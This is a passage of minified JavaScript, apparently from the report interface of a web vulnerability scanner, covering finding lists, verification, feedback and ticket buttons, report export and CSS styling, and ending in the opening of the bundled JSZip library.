    </div>`}),s+="</div>",s}function oa(){const e=document.getElementById("result-content")||document.getElementById("result-container");!e||e.dataset.srcResultBound==="1"||(e.dataset.srcResultBound="1",e.addEventListener("click",function(t){const i=t.target.closest(".src-list-item");if(i){const u=parseInt(i.dataset.index,10);pa(u);return}const s=t.target.closest(".src-detail-tab");if(s){const u=s.dataset.tab,g=s.closest(".src-detail-card");if(!g)return;g.querySelectorAll(".src-detail-tab").forEach(c=>c.classList.remove("active")),s.classList.add("active"),g.querySelectorAll(".src-detail-panel").forEach(c=>{c.classList.toggle("active",c.dataset.panel===u)});return}const r=t.target.closest(".src-fix-tab");if(r){vt=r.dataset.tab,document.querySelectorAll(".src-fix-tab").forEach(u=>u.classList.remove("active")),r.classList.add("active"),document.querySelectorAll(".src-fix-panel").forEach(u=>{u.classList.toggle("active",u.dataset.panel===vt),u.classList.toggle("hidden",u.dataset.panel!==vt)});return}const a=t.target.closest(".src-copy-btn");if(a){const u=a.dataset.copy||"";Pt(u).then(()=>z("已复制到剪贴板"));return}const o=t.target.closest(".src-export-btn");if(o){o.id==="src-copy-summary"?la():da();return}const n=t.target.closest(".src-filter-btn");if(n&&n.dataset.action==="toggle-fp-filter"){ot=!ot;const u=ot?Te.filter(c=>!c.is_likely_fp):Te;Rt=0;const g=document.getElementById("src-detail-panel");g&&(g.innerHTML=pi(u[0]));return}t.target.closest(".src-action-btn")&&ca(t)}))}async function la(){if(!Pe)return;const t=Array.from(document.querySelectorAll(".finding-card")).slice(0,3).map((r,a)=>{const o=r.querySelector(".finding-title"),n=r.querySelector(".finding-severity");return`${a+1}. ${o?o.textContent.trim():"未命名项"}${n?`（${n.textContent.trim()}）`:""}`}).filter(Boolean),i=Math.max(0,(Qt.total||0)-(Qt.fp_count||0)),s=["报告摘要","扫描 ID: "+Pe,"URL: "+Zi,"安全评分: "+Kn,"总计: "+(Qt.total||0),"待处理: "+i,t.length?`重点项:
`+t.join(`
`):"重点项: 无","建议: 优先处理高危和严重项，修复后复测。"].join(`
`);await Pt(s),z("报告摘要已复制")}async function da(){if(Pe)try{const t=await(await Ns({scan_id:Pe,format:"markdown"})).blob(),i=URL.createObjectURL(t),s=document.createElement("a");s.href=i,s.download=`src-report-${Pe}.md`,document.body.appendChild(s),s.click(),document.body.removeChild(s),URL.revokeObjectURL(i),z("SRC 报告已开始下载")}catch(e){ve(e,"导出失败："+(e&&e.message?e.message:"未知错误"))}}async function ca(e){const t=e.target.closest(".src-action-btn")||e.currentTarget,i=t.dataset.action,s=t.dataset.findingId,r=Te.find(n=>n.id===s);if(!Pe||!r)return;if(i==="verify"){t.textContent="验证中...",t.disabled=!0;try{const n=await Ds({scan_id:Pe,finding_id:s,url:r.url||Zi});if(n&&n.success){const l=n.reproducible===!0?"仍可复现":n.reproducible===!1?"已无法复现":"需人工复测";z(`验证完成：${l}`)}else z("验证失败："+(n&&n.error?n.error:"未知错误"))}catch(n){ve(n,"验证请求失败")}finally{t.textContent="验证复现",t.disabled=!1}return}if(i==="poc"){t.textContent="验证中...",t.disabled=!0;try{const n=await $s({scan_id:Pe,finding_id:s});if(n&&n.success){const l=Te.findIndex(p=>p.id===s);l>=0&&n.finding&&(Te[l]=n.finding);const u=n.verification_status;z(`PoC 验证完成：${u==="confirmed"?"已确认可利用":u==="probable"?"高度可疑（建议人工确认）":"证据不足，建议人工复核"}（得分 ${n.verification_score}/100）`);const c=document.getElementById("src-detail-panel");if(c){const p=l>=0?Te[l]:r;c.innerHTML=pi(p,l>=0?l:Rt)}}else z("验证失败："+(n&&n.error?n.error:"未知错误"))}catch(n){ve(n,"验证请求失败")}finally{t.textContent="🔬 PoC 验证",t.disabled=!1}return}const a=i==="fp"?"标记中...":i==="ticket"?"创建中...":"提交中...",o=i==="fp"?"标记误报":i==="ticket"?"工单":"确认有效";t.textContent=a,t.disabled=!0;try{if(i==="ticket"){const n=await Ss({scan_id:Pe,finding_name:r.title||s,severity:r.severity||"low",fix_code:r.fix_code&&r.fix_code.generic?r.fix_code.generic:"",notes:r.fix_suggestion||r.description||""});n&&n.success?(z("工单已创建"),setTimeout(function(){Xs("tickets")},300)):z("工单失败："+(n&&n.error?n.error:"未知错误"))}else{const n=await Zn({scan_id:Pe,finding_name:r.title||s,finding_type:r.type||"",is_false_positive:i==="fp",is_confirmed:i==="confirm"});n&&n.success?n.feedback_id==null?z("反馈未保存：请登录后再标记，否则不会记入反馈闭环"):z(i==="fp"?"误报，后续会用于优化检测":"已确认漏洞，已记录到反馈闭环"):z("反馈提交失败："+(n&&n.error?n.error:"未知错误"))}}catch(n){ve(n,i==="ticket"?"工单创建失败":"反馈请求失败")}finally{t.textContent=o,t.disabled=!1}}function pa(e){Rt=e,document.querySelectorAll(".src-list-item").forEach((i,s)=>{i.classList.toggle("active",s===e)});const t=document.getElementById("src-detail-panel");t&&(t.innerHTML=pi(Te[e]))}function ua(){if(document.getElementById("src-result-styles"))return;const e=document.createElement("style");e.id="src-result-styles",e.textContent=`
    .src-report-header { display:flex; gap:20px; align-items:center; background:var(--bg-card); border:1px solid var(--border); border-radius:var(--radius); padding:20px; margin-bottom:16px; }
    .src-score-wrap { flex:0 0 auto; }
    .src-score-ring { width:110px; height:110px; border-radius:50%; display:flex; flex-direction:column; align-items:center; justify-content:center; border:3px solid rgba(255,255,255,0.1); }
    .src-score-value { font-size:34px; font-weight:800; line-height:1; }
    .src-score-label { font-size:11px; opacity:0.85; margin-top:4px; }
    .src-report-meta { flex:1; min-width:0; }
    .src-report-title-row { display:flex; align-items:center; gap:12px; flex-wrap:wrap; margin-bottom:10px; }
    .src-report-url { font-family:var(--font); font-size:13px; color:var(--text-secondary); word-break:break-all; }
    .src-report-stats { display:flex; gap:10px; flex-wrap:wrap; margin-bottom:12px; }
    .src-stat { min-width:64px; text-align:center; padding:8px 10px; border-radius:var(--radius-sm); background:var(--bg-secondary); border:1px solid var(--border-light); }
    .src-stat .num { font-size:18px; font-weight:700; }
    .src-stat .label { font-size:11px; color:var(--text-secondary); }
    .src-stat.critical .num { color:#c75450; }
    .src-stat.high .num { color:#f0a732; }
    .src-stat.medium .num { color:#f0a732; }
    .src-stat.low .num { color:#73c990; }
    .src-stat.info .num { color:#808080; }
    .src-stat.total .num { color:var(--primary-light); }
    .src-report-submeta { display:flex; gap:12px; flex-wrap:wrap; font-size:12px; color:var(--text-secondary); }
    .meta-item { background:var(--token-bg); padding:3px 8px; border-radius:var(--radius-xs); }
    .src-report-actions { margin-top:12px; }
    .src-export-btn { background:var(--primary); color:#fff; border:none; padding:6px 14px; border-radius:var(--radius-xs); font-size:12px; cursor:pointer; }
    .src-export-btn:hover { background:var(--primary-light); }
    .src-report-capability { margin-top:12px; padding:12px 14px; border-radius:var(--radius-sm); background:rgba(115,201,144,0.08); border:1px solid rgba(115,201,144,0.18); }
    .src-report-capability-title { font-size:12px; font-weight:700; margin-bottom:8px; color:#73c990; }
    .src-report-capability-grid { display:grid; grid-template-columns:repeat(3, minmax(0, 1fr)); gap:10px; }
    .src-report-capability-item { background:rgba(255,255,255,0.03); border:1px solid var(--border-light); border-radius:var(--radius-xs); padding:8px 10px; display:flex; flex-direction:column; gap:4px; }
    .src-report-capability-item span { font-size:11px; color:var(--text-secondary); }
    .src-report-capability-item strong { font-size:13px; color:var(--text-primary); }
    .src-report-capability-text { margin-top:8px; font-size:12px; color:var(--text-secondary); line-height:1.7; }
    @media (max-width: 900px) { .src-report-capability-grid { grid-template-columns:1fr; } }
    .src-report-priority-list { display:grid; gap:8px; margin-top:10px; }
    .src-report-priority-item { display:flex; gap:10px; align-items:flex-start; padding:10px 12px; border:1px solid var(--border-light); border-radius:var(--radius-xs); background:rgba(255,255,255,0.03); }
    .src-report-priority-index { width:18px; height:18px; border-radius:999px; display:inline-flex; align-items:center; justify-content:center; background:rgba(115,201,144,0.18); color:#73c990; font-size:11px; font-weight:700; flex:0 0 auto; margin-top:1px; }
    .src-surface-overview { margin-bottom:16px; padding:16px 18px; background:linear-gradient(180deg, rgba(75,110,175,0.12), rgba(75,110,175,0.04)); border:1px solid rgba(75,110,175,0.24); border-radius:var(--radius); }
    .src-surface-overview-head { display:flex; align-items:flex-start; justify-content:space-between; gap:12px; margin-bottom:12px; }
    .src-surface-overview-title { font-size:14px; font-weight:700; color:var(--text-primary); }
    .src-surface-overview-subtitle { margin-top:3px; font-size:12px; color:var(--text-secondary); line-height:1.5; }
    .src-surface-overview-pill { font-size:11px; font-weight:700; color:var(--primary-light); background:rgba(75,110,175,0.12); border:1px solid rgba(75,110,175,0.24); border-radius:999px; padding:4px 10px; white-space:nowrap; }
    .src-surface-grid { display:grid; grid-template-columns:repeat(4, minmax(0, 1fr)); gap:10px; }
    @media (max-width: 1100px) { .src-surface-grid { grid-template-columns:repeat(2, minmax(0, 1fr)); } }
    @media (max-width: 640px) { .src-surface-grid { grid-template-columns:1fr; } .src-surface-overview-head { flex-direction:column; } }
    .surface-card { padding:12px; border-radius:var(--radius-sm); border:1px solid var(--border-light); background:rgba(255,255,255,0.03); display:flex; flex-direction:column; gap:8px; }
    .surface-card.critical { border-color:rgba(199,84,80,0.34); background:rgba(199,84,80,0.08); }
    .surface-card.medium { border-color:rgba(240,167,50,0.34); background:rgba(240,167,50,0.08); }
    .surface-card.low { border-color:rgba(115,201,144,0.28); background:rgba(115,201,144,0.06); }
    .surface-card-head { display:flex; align-items:center; justify-content:space-between; gap:10px; }
    .surface-card-title { font-size:13px; font-weight:700; color:var(--text-primary); }
    .surface-card-badge { font-size:10px; font-weight:700; text-transform:uppercase; letter-spacing:0.2px; color:var(--text-secondary); background:var(--token-bg); padding:2px 6px; border-radius:999px; }
    .surface-card-count { font-size:26px; font-weight:800; line-height:1; color:var(--text-primary); }
    .surface-card-detail { font-size:11px; color:var(--text-secondary); line-height:1.5; }

    .src-quality-panel { background:var(--bg-card); border:1px solid var(--border); border-radius:var(--radius); margin-bottom:16px; overflow:hidden; }
    .src-quality-header { display:flex; align-items:center; gap:20px; padding:14px 18px; cursor:pointer; }
    .src-quality-score-wrap { display:flex; flex-direction:column; align-items:center; gap:4px; }
    .src-quality-ring { width:48px; height:48px; border-radius:50%; border:3px solid; display:flex; align-items:center; justify-content:center; }
    .src-quality-title { font-size:11px; color:var(--text-secondary); }
    .src-quality-bars { flex:1; display:flex; flex-direction:column; gap:6px; }
    .src-quality-bar-row { display:flex; align-items:center; gap:10px; }
    .src-quality-bar-label { width:50px; font-size:12px; color:var(--text-secondary); text-align:right; }
    .src-quality-bar { flex:1; height:8px; background:var(--bg-secondary); border-radius:4px; overflow:hidden; }
    .src-quality-bar-fill { height:100%; border-radius:4px; transition:width 0.6s ease; }
    .src-quality-bar-val { width:28px; font-size:12px; font-weight:600; text-align:right; }
    .src-quality-note { font-size:12px; color:var(--text-secondary); }
    .src-quality-expand { background:var(--bg-secondary); border:1px solid var(--border); color:var(--text-secondary); padding:4px 10px; border-radius:var(--radius-xs); font-size:11px; cursor:pointer; white-space:nowrap; }
    .src-quality-expand:hover { border-color:var(--primary); color:var(--primary-light); }
    .src-quality-detail { padding:0 18px 14px; border-top:1px solid var(--border-light); }
    .src-quality-grid { display:grid; grid-template-columns:1fr 1fr; gap:14px; margin-top:12px; }
    @media (max-width:700px) { .src-quality-grid { grid-template-columns:1fr; } }
    .src-quality-section { }
    .src-quality-section-title { font-size:12px; font-weight:700; color:var(--text-secondary); margin-bottom:8px; }
    .src-quality-section-body { display:flex; flex-direction:column; gap:4px; }
    .src-quality-kv { display:flex; justify-content:space-between; align-items:center; font-size:12px; }
    .src-quality-kv span { color:var(--text-secondary); }
    .src-quality-kv code { background:var(--token-bg); padding:2px 6px; border-radius:var(--radius-xs); font-size:11px; }
    .src-quality-dedup { display:flex; align-items:center; gap:8px; margin-top:12px; padding:10px; background:var(--bg-secondary); border-radius:var(--radius-sm); flex-wrap:wrap; }
    .src-quality-label { font-size:12px; font-weight:700; color:var(--text-secondary); }
    .src-quality-stat { font-size:13px; font-weight:600; }
    .src-quality-stat.highlight { color:var(--primary-light); }
    .src-quality-arrow { color:var(--text-secondary); }
    .src-quality-tag { background:var(--token-bg); padding:2px 8px; border-radius:10px; font-size:11px; color:var(--text-secondary); }
    .src-quality-recommendations { margin-top:12px; }
    .src-quality-rec-list { margin:0; padding-left:18px; font-size:12px; color:var(--text-secondary); }
    .src-quality-rec-list li { margin-bottom:4px; line-height:1.5; }

    .src-result-layout { display:grid; grid-template-columns:380px 1fr; gap:16px; }
    @media (max-width:900px) { .src-result-layout { grid-template-columns:1fr; } }

    .src-result-sidebar { background:var(--bg-card); border:1px solid var(--border); border-radius:var(--radius); overflow:hidden; max-height:calc(100vh - 220px); display:flex; flex-direction:column; }
    .src-list-header { padding:12px 14px; border-bottom:1px solid var(--border-light); font-weight:700; font-size:13px; display:flex; align-items:center; justify-content:space-between; }
    .src-list-count { background:var(--primary); color:#fff; font-size:11px; padding:2px 8px; border-radius:10px; }
    .src-list-items { overflow-y:auto; flex:1; padding:6px; }
    .src-list-item { padding:10px 12px; border-radius:var(--radius-sm); cursor:pointer; border-left:3px solid transparent; margin-bottom:4px; transition:background .12s; }
    .src-list-item:hover { background:var(--bg-secondary); }
    .src-list-item.active { background:var(--verify-selected); border-left-color:var(--primary); }
    .src-list-item.critical { border-left-color:#c75450; }
    .src-list-item.high { border-left-color:#c75450; }
    .src-list-item.medium { border-left-color:#f0a732; }
    .src-list-item.low { border-left-color:#73c990; }
    .src-list-item.info { border-left-color:#808080; }
    .src-list-row { display:flex; align-items:center; gap:8px; }
    .src-list-row.top { align-items:flex-start; }
    .src-list-row.meta { margin-top:6px; flex-wrap:wrap; font-size:11px; }
    .src-sev-badge { font-size:10px; font-weight:700; padding:2px 7px; border-radius:var(--radius-xs); color:#fff; white-space:nowrap; flex:0 0 auto; }
    .src-sev-badge.critical { background:#c75450; }
    .src-sev-badge.high { background:#c75450; }
    .src-sev-badge.medium { background:#f0a732; color:#000; }
    .src-sev-badge.low { background:#73c990; color:#000; }
    .src-sev-badge.info { background:#808080; }
    .src-list-title { font-size:13px; font-weight:600; color:var(--text-primary); flex:1; word-break:break-word; line-height:1.4; }
    .src-list-type { font-size:10px; background:var(--token-bg); padding:2px 6px; border-radius:var(--radius-xs); color:var(--text-secondary); }
    .src-list-surface { font-size:10px; background:rgba(115,201,144,0.12); color:#73c990; padding:2px 6px; border-radius:var(--radius-xs); }
    .src-list-param { font-size:10px; background:rgba(75,110,175,0.15); color:var(--primary-light); padding:2px 6px; border-radius:var(--radius-xs); }
    .src-list-host { color:var(--text-secondary); font-family:var(--font); white-space:nowrap; overflow:hidden; text-overflow:ellipsis; max-width:180px; }
    .src-list-confidence { font-size:11px; color:var(--text-secondary); margin-left:auto; text-transform:uppercase; }
    .src-list-fp-tag { background:#c7545022; color:#c75450; font-size:10px; padding:1px 5px; border-radius:3px; font-weight:700; }
    .src-list-fp-tag-alert { background:rgba(240,167,50,0.18); color:#f0a732; }
    .src-list-fp-tag-alert.fp { background:rgba(199,84,80,0.18); color:#c75450; }
    .src-list-fp-tag-alert.info { background:rgba(128,128,128,0.18); color:#808080; }
    .src-list-merged { background:var(--primary); color:#fff; font-size:10px; padding:1px 5px; border-radius:3px; font-weight:600; }
    .src-list-corr { background:var(--token-bg); color:var(--text-secondary); font-size:10px; padding:1px 5px; border-radius:3px; font-family:var(--font); }
    .src-list-v { font-size:10px; padding:1px 5px; border-radius:3px; font-weight:700; margin-left:4px; }
    .src-list-v.confirmed { background:rgba(115,201,144,0.2); color:#73c990; }
    .src-list-v.probable { background:rgba(240,167,50,0.2); color:#f0a732; }
    .src-list-v.suspected { background:rgba(199,84,80,0.2); color:#c75450; }
    .src-list-fb { font-size:10px; padding:1px 5px; border-radius:3px; font-weight:700; margin-left:4px; }
    .src-list-fb.confirmed { background:rgba(115,201,144,0.2); color:#73c990; }
    .src-list-fb.fp { background:rgba(128,128,128,0.2); color:#808080; }
    .src-list-confidence.high { color:#73c990; }
    .src-list-confidence.medium { color:#f0a732; }
    .src-list-confidence.low { color:#c75450; }
    .verification-badge { display:flex; gap:4px; align-items:center; }
    .verification-badge span { font-size:10px; padding:1px 5px; border-radius:3px; font-weight:600; }
    .v-confirmed { background:rgba(115,201,144,0.2); color:#73c990; }
    .v-probable { background:rgba(240,167,50,0.2); color:#f0a732; }
    .v-suspected { background:rgba(199,84,80,0.2); color:#c75450; }

    .src-result-detail { max-height:calc(100vh - 220px); overflow-y:auto; }
    .src-detail-card { background:var(--bg-card); border:1px solid var(--border); border-radius:var(--radius); padding:0; display:flex; flex-direction:column; }
    .src-detail-header { border-bottom:1px solid var(--border-light); padding:16px 18px 14px; }
    .src-detail-title-row { display:flex; align-items:flex-start; gap:10px; margin-bottom:10px; }
    .src-detail-severity { font-size:11px; font-weight:700; padding:3px 10px; border-radius:var(--radius-xs); color:#fff; white-space:nowrap; }
    .src-detail-severity.critical { background:#c75450; }
    .src-detail-severity.high { background:#c75450; }
    .src-detail-severity.medium { background:#f0a732; color:#000; }
    .src-detail-severity.low { background:#73c990; color:#000; }
    .src-detail-severity.info { background:#808080; }
    .src-detail-title { font-size:17px; font-weight:700; margin:0; color:var(--text-primary); flex:1; line-height:1.4; }
    .src-detail-status { font-size:11px; padding:2px 8px; border-radius:var(--radius-xs); margin-left:auto; border:1px solid var(--border-light); }
    .src-detail-status.open { background:rgba(240,167,50,0.12); color:#f0a732; border-color:rgba(240,167,50,0.3); }
    .src-detail-status.confirmed { background:rgba(199,84,80,0.15); color:#c75450; border-color:rgba(199,84,80,0.3); }
    .src-detail-status.false_positive { background:rgba(128,128,128,0.15); color:#808080; border-color:rgba(128,128,128,0.3); }
    .src-detail-status.fixed { background:rgba(115,201,144,0.15); color:#73c990; border-color:rgba(115,201,144,0.3); }
    .src-detail-subtitle { display:flex; gap:10px; flex-wrap:wrap; align-items:center; font-size:12px; color:var(--text-secondary); }
    .src-detail-id { background:var(--token-bg); padding:2px 6px; border-radius:var(--radius-xs); }
    .src-detail-type { color:var(--primary-light); font-weight:600; }
    .src-detail-cwe { background:rgba(199,84,80,0.12); color:#e08e8a; padding:2px 8px; border-radius:var(--radius-xs); }
    .src-detail-owasp { background:rgba(75,110,175,0.12); color:var(--primary-light); padding:2px 8px; border-radius:var(--radius-xs); }
    .src-detail-cvss { background:rgba(240,167,50,0.12); color:#f0a732; padding:2px 8px; border-radius:var(--radius-xs); }
    .src-detail-score { background:rgba(115,201,144,0.12); color:#73c990; padding:2px 8px; border-radius:var(--radius-xs); }
    .src-detail-confidence { background:var(--token-bg); color:var(--text-secondary); padding:2px 8px; border-radius:var(--radius-xs); }
    .src-detail-fp-badge { background:rgba(199,84,80,0.15); color:#c75450; padding:2px 8px; border-radius:var(--radius-xs); font-weight:600; }
    .src-detail-verify-badge { padding:2px 8px; border-radius:var(--radius-xs); font-weight:600; }
    .src-detail-verify-badge.verified { background:rgba(115,201,144,0.15); color:#73c990; }
    .src-detail-verify-badge.unverified { background:rgba(240,167,50,0.15); color:#f0a732; }
    .src-detail-verify-badge.confirmed { background:rgba(115,201,144,0.15); color:#73c990; }
    .src-detail-verify-badge.probable { background:rgba(240,167,50,0.15); color:#f0a732; }
    .src-detail-verify-badge.suspected { background:rgba(199,84,80,0.15); color:#c75450; }
    .src-fp-banner { margin:12px 0 4px; padding:12px 14px; border:1px solid rgba(240,167,50,0.35); border-radius:var(--radius-sm); background:linear-gradient(135deg, rgba(240,167,50,0.12), rgba(199,84,80,0.08)); }
    .src-fp-banner-title { font-size:13px; font-weight:700; color:#f0a732; margin-bottom:4px; }
    .src-fp-banner-desc { font-size:12px; color:var(--text-secondary); line-height:1.6; }

    .src-fp-reasons { margin-top:8px; }
    .src-fp-reasons ul { margin:0; padding-left:18px; }
    .src-fp-reasons li { font-size:12px; color:var(--text-secondary); margin-bottom:3px; }

    .src-detail-tabs { display:flex; border-bottom:1px solid var(--border-light); background:var(--bg-secondary); }
    .src-detail-tab { background:transparent; border:none; border-bottom:2px solid transparent; color:var(--text-secondary); padding:10px 16px; font-size:12px; font-weight:600; cursor:pointer; }
    .src-detail-tab:hover { color:var(--text-primary); }
    .src-detail-tab.active { color:var(--primary-light); border-bottom-color:var(--primary); background:rgba(75,110,175,0.08); }
    .src-detail-panel { display:none; padding:18px; }
    .src-detail-panel.active { display:block; }

    .src-detail-section { margin-bottom:18px; }
    .src-section-title { font-size:12px; font-weight:700; color:var(--text-primary); margin-bottom:8px; display:flex; align-items:center; gap:6px; text-transform:uppercase; letter-spacing:0.3px; }
    .src-section-body { font-size:13px; color:var(--text); line-height:1.7; }
    .src-kv { display:flex; gap:10px; margin-bottom:6px; align-items:flex-start; }
    .src-k { min-width:60px; color:var(--text-secondary); font-size:12px; }
    .src-v { flex:1; word-break:break-all; }
    .src-repro-steps { padding-left:18px; margin:0; }
    .src-repro-steps li { margin-bottom:6px; }

    .src-evidence-row { display:flex; align-items:center; gap:10px; margin-bottom:10px; flex-wrap:wrap; }
    .src-evidence-label { font-size:12px; color:var(--text-secondary); min-width:60px; }
    .src-payload { background:#3b0d0d; color:#fecaca; padding:6px 10px; border-radius:var(--radius-xs); border:1px solid rgba(199,84,80,0.35); font-size:12px; word-break:break-all; flex:1; }
    .src-signature { background:#2b2b2b; color:#bbbbbb; padding:6px 10px; border-radius:var(--radius-xs); border:1px solid var(--border-light); font-size:12px; word-break:break-all; flex:1; font-family:var(--font); }
    .src-traffic-viewer { display:grid; grid-template-columns:1fr 1fr; gap:12px; }
    @media (max-width:1100px) { .src-traffic-viewer { grid-template-columns:1fr; } }
    .src-traffic-panel { background:var(--code-bg); border:1px solid var(--border-light); border-radius:var(--radius-sm); overflow:hidden; display:flex; flex-direction:column; min-height:180px; }
    .src-traffic-header { display:flex; align-items:center; justify-content:space-between; padding:8px 12px; background:var(--bg-secondary); border-bottom:1px solid var(--border-light); font-size:12px; font-weight:600; color:var(--text-secondary); }
    .src-traffic-header .src-copy-btn { margin:0; }
    .src-traffic-panel pre { margin:0; padding:12px; overflow:auto; max-height:420px; flex:1; }
    .src-traffic-panel code { font-family:var(--font); font-size:12px; color:var(--code-color); white-space:pre-wrap; word-break:break-all; }
    .src-screenshot-row img { max-width:100%; border:1px solid var(--border-light); border-radius:var(--radius-sm); margin-top:6px; }
    .src-no-evidence { color:var(--text-secondary); font-size:12px; }

    .src-fix-tabs { display:flex; gap:6px; flex-wrap:wrap; margin-bottom:10px; }
    .src-fix-tab { background:var(--bg-secondary); border:1px solid var(--border-light); color:var(--text-secondary); padding:5px 12px; border-radius:var(--radius-xs); cursor:pointer; font-size:12px; }
    .src-fix-tab.active { background:var(--primary); color:#fff; border-color:var(--primary); }
    .src-fix-panel { background:var(--code-bg); border:1px solid var(--border-light); border-radius:var(--radius-sm); padding:12px; position:relative; }
    .src-fix-panel.hidden { display:none; }
    .src-fix-panel pre { margin:0; overflow:auto; max-height:360px; }
    .src-fix-panel code { font-family:var(--font); font-size:12px; color:var(--code-color); white-space:pre-wrap; word-break:break-all; }

    .src-copy-btn { background:rgba(75,110,175,0.15); border:1px solid rgba(75,110,175,0.3); color:var(--primary-light); padding:4px 10px; border-radius:var(--radius-xs); cursor:pointer; font-size:11px; }
    .src-copy-btn:hover { background:var(--primary); color:#fff; }
    .src-references { padding-left:18px; margin:0; }
    .src-references li { margin-bottom:6px; word-break:break-all; }
    .src-detail-actions { display:flex; gap:10px; flex-wrap:wrap; padding:0 18px 18px; }
    .src-action-btn { background:var(--bg-secondary); border:1px solid var(--border-light); color:var(--text-secondary); padding:6px 14px; border-radius:var(--radius-xs); cursor:pointer; font-size:12px; }
    .src-action-btn:hover { border-color:var(--primary); color:var(--primary-light); }
    .src-action-btn.verify { background:rgba(75,110,175,0.12); color:var(--primary-light); border-color:rgba(75,110,175,0.3); }
    .src-action-btn.false-positive { background:rgba(115,201,144,0.12); color:#73c990; border-color:rgba(115,201,144,0.3); }
    .src-action-btn.confirm { background:rgba(199,84,80,0.12); color:#c75450; border-color:rgba(199,84,80,0.3); }
    .src-action-btn.ticket { background:rgba(75,110,175,0.12); color:var(--primary-light); border-color:rgba(75,110,175,0.3); }
    .src-detail-footer { font-size:12px; color:var(--text-secondary); border-top:1px solid var(--border-light); padding:12px 18px; }
    .src-empty { padding:30px; text-align:center; color:var(--text-secondary); }
    .src-empty-detail { padding:40px; text-align:center; color:var(--text-secondary); background:var(--bg-card); border:1px solid var(--border); border-radius:var(--radius); }
  `,document.head.appendChild(e)}function fa(){ua()}var Wt=typeof globalThis<"u"?globalThis:typeof window<"u"?window:typeof global<"u"?global:typeof self<"u"?self:{};function ga(e){return e&&e.__esModule&&Object.prototype.hasOwnProperty.call(e,"default")?e.default:e}function Zt(e){throw new Error('Could not dynamically require "'+e+'". Please configure the dynamicRequireTargets or/and ignoreDynamicRequires option of @rollup/plugin-commonjs appropriately for this require call to work.')}var wi={exports:{}};/*!

JSZip v3.10.1 - A JavaScript class for generating and reading zip files
<http://stuartk.com/jszip>

(c) 2009-2016 Stuart Knightley <stuart [at] stuartk.com>
Dual licenced under the MIT license or GPLv3. See https://raw.github.com/Stuk/jszip/main/LICENSE.markdown.

JSZip uses the library pako released under the MIT license :
https://github.com/nodeca/pako/blob/main/LICENSE
*/var hn;function va(){return hn||(hn=1,(function(e,t){(function(i){e.exports=i()})(function(){return(function i(s,r,a){function o(u,g){if(!r[u]){if(!s[u]){var c=typeof Zt=="function"&&Zt;if(!g&&c)return c(u,!0);if(n)return n(u,!0);var p=new Error("Cannot find module '"+u+"'");throw p.code="MODULE_NOT_FOUND",p}var v=r[u]={exports:{}};s[u][0].call(v.exports,function(b){var h=s[u][1][b];return o(h||b)},v,v.exports,i,s,r,a)}return r[u].exports}for(var n=typeof Zt=="function"&&Zt,l=0;l<a.length;l++)o(a[l]);return o})({1:[function(i,s,r){var a=i("./utils"),o=i("./support"),n="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=";r.encode=function(l){for(var u,g,c,p,v,b,h,m=[],y=0,x=l.length,w=x,I=a.getTypeOf(l)!=="string";y<l.length;)w=x-y,c=I?(u=l[y++],g=y<x?l[y++]:0,y<x?l[y++]:0):(u=l.charCodeAt(y++),g=y<x?l.charCodeAt(y++):0,y<x?l.charCodeAt(y++):0),p=u>>2,v=(3&u)<<4|g>>4,b=1<w?(15&g)<<2|c>>6:64,h=2<w?63&c:64,m.push(n.charAt(p)+n.charAt(v)+n.charAt(b)+n.charAt(h));return m.join("")},r.decode=function(l){var u,g,c,p,v,b,h=0,m=0,y="data:";if(l.substr(0,y.length)===y)throw new Error("Invalid base64 input, it looks like a data url.");var x,w=3*(l=l.replace(/[^A-Za-z0-9+/=]/g,"")).length/4;if(l.charAt(l.length-1)===n.charAt(64)&&w--,l.charAt(l.length-2)===n.charAt(64)&&w--,w%1!=0)throw new Error("Invalid base64 input, bad content length.");for(x=o.uint8array?new Uint8Array(0|w):new Array(0|w);h<l.length;)u=n.indexOf(l.charAt(h++))<<2|(p=n.indexOf(l.charAt(h++)))>>4,g=(15&p)<<4|(v=n.indexOf(l.charAt(h++)))>>2,c=(3&v)<<6|(b=n.indexOf(l.charAt(h++))),x[m++]=u,v!==64&&(x[m++]=g),b!==64&&(x[m++]=c);return x}},{"./support":30,"./utils":32}],2:[function(i,s,r){var a=i("./external"),o=i("./stream/DataWorker"),n=i("./stream/Crc32Probe"),l=i("./stream/DataLengthProbe");function u(g,c,p,v,b){this.compressedSize=g,this.uncompressedSize=c,this.crc32=p,this.compression=v,this.compressedContent=b}u.prototype={getContentWorker:function(){var g=new o(a.Promise.resolve(this.compressedContent)).pipe(this.compression.uncompressWorker()).pipe(new l("data_length")),c=this;return g.on("end",function(){if(this.streamInfo.data_length!==c.uncompressedSize)throw new Error("Bug : uncompressed data size mismatch")}),g},getCompressedWorker:function(){return new o(a.Promise.resolve(this.compressedContent)).withStreamInfo("compressedSize",this.compressedSize).withStreamInfo("uncompressedSize",this.uncompressedSize).withStreamInfo("crc32",this.crc32).withStreamInfo("compression",this.compression)}},u.createWorkerFrom=function(g,c,p){return g.pipe(new n).pipe(new l("uncompressedSize")).pipe(c.compressWorker(p)).pipe(new l("compressedSize")).withStreamInfo("compression",c)},s.exports=u},{"./external":6,"./stream/Crc32Probe":25,"./stream/DataLengthProbe":26,"./stream/DataWorker":27}],3:[function(i,s,r){var a=i("./stream/GenericWorker");r.STORE={magic:"\0\0",compressWorker:function(){return new a("STORE compression")},uncompressWorker:function(){return new a("STORE decompression")}},r.DEFLATE=i("./flate")},{"./flate":7,"./stream/GenericWorker":28}],4:[function(i,s,r){var a=i("./utils"),o=(function(){for(var n,l=[],u=0;u<256;u++){n=u;for(var g=0;g<8;g++)n=1&n?3988292384^n>>>1:n>>>1;l[u]=n}return l})();s.exports=function(n,l){return n!==void 0&&n.length?a.getTypeOf(n)!=="string"?(function(u,g,c,p){var v=o,b=p+c;u^=-1;for(var h=p;h<b;h++)u=u>>>8^v[255&(u^g[h])];return-1^u})(0|l,n,n.length,0):(function(u,g,c,p){var v=o,b=p+c;u^=-1;for(var h=p;h<b;h++)u=u>>>8^v[255&(u^g.charCodeAt(h))];return-1^u})(0|l,n,n.length,0):0}},{"./utils":32}],5:[function(i,s,r){r.base64=!1,r.binary=!1,r.dir=!1,r.createFolders=!0,r.date=null,r.compression=null,r.compressionOptions=null,r.comment=null,r.unixPermissions=null,r.dosPermissions=null},{}],6:[function(i,s,r){var a=null;a=typeof Promise<"u"?Promise:i("lie"),s.exports={Promise:a}},{lie:37}],7:[function(i,s,r){var a=typeof Uint8Array<"u"&&typeof Uint16Array<"u"&&typeof 